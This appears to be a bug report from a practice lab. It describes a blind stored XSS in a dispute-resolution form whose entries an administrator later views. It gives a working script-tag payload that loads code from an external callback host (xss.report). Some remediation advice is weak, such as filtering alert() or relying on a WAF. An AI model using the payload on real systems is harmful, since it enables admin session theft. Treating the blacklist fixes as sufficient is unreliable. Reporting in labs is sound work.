## Title
Blind XSS - DisputeDesk Dispute Resolution
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://disputedesk.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
The dispute submission form accepts user-controlled input in multiple fields, including Name, Phone, Company / merchant, Transaction reference, What happened, Desired resolution, and Evidence summary. The submitted values are stored and later displayed in the administrative interface. The screenshots show a dispute being submitted and subsequently appearing in the admin dashboard, along with an external XSS callback received through xss.report. This indicates a potential blind stored XSS vulnerability, where the payload is triggered when an administrator views the submitted case.

## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1.Open the dispute submission page: https://disputedesk.pwnedbox.site/file.php
2.Enter the following payload into the Name field: "><script src=https://xss.report/c/akarshit></script>
3.Submit the dispute form. The same payload was also entered into other text fields shown in the screenshots.
4.Note the generated case reference after submission.
5.Open the administrative login page: https://disputedesk.pwnedbox.site/admin/login.php
6.Sign in using the lab-provided default credentials shown on the page.
7.Navigate to the admin dashboard and view the submitted case.
8.Observe that the submitted input is displayed in the case information.
9.Check the xss.report callback dashboard and verify that the external callback was received.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
Image1:Payload entered into multiple dispute form fields, including Name, Phone, Company / merchant, and Transaction reference.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/57ee23c0-f1e3-401a-aa77-b448b3697325" />

Image 2: Admin login page displaying the lab-provided default credentials.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/a6ac739a-5f58-4c08-a43d-4c7f5c46e07f" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
1.It allows attackers to hijack user session

2.It potentially leads to full account takeover

3.It allows to perform unauthorized actions within the vulnerable application


## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1.Filter out HTML tags like: <script>, <img>, <svg> from the Report Name field before saving anything to the database

2.Filter out JavaScript methods like: alert(), confirm(), prompt() so even if a tag slips through the method won't execute

3.If you're using PHP then use htmlspecialchars() function before rendering any user input back to the page

4.Use Cloudflare as they have so many WAF rules that almost all XSS payloads will be blocked automatically before even reaching the server
